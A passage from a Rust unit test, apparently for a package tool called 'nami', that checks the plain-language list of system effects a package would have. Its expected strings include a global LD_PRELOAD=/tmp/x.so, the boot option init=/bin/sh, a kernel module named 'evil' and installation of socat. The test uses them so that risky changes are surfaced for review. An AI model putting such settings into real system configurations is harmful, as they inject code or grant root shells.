            "leaves out nano",
            "everyone's environment: LD_PRELOAD=/tmp/x.so",
            "boot kernel-options: init=/bin/sh",
            "drivers kernel-modules: evil",
            "also installs: socat",
            "name-lookup: mdns",
        ] {
            assert!(l.iter().any(|x| x == want), "{want} not in {l:#?}");
        }
        // nixpkgs' git by its name; what nami has of its own as nami's.
        let l = lines("from nixpkgs import git\nfrom nami import backup\n\npackage x {\n\tpackages {\n\t\tgit\n\t\tbackup\n\t}\n}\n", Scope::System, false);
        assert!(l.iter().any(|x| x == "also installs: git, nami:backup"), "{l:#?}");
        let e = of_text(text, Scope::System, false);
        assert_eq!(tags(&e), vec!["system files", "setuid", "login rules", "system settings", "shell init", "boot"]);
        // Each setup key is said by some effect.
        let (_, setup) = crate::build::split_package(text).unwrap();
        for k in setup.keys().filter_map(Value::as_str) {
            assert!(e.iter().any(|x| key_of(x) == Some(k)), "{k}");
        }
    }
}
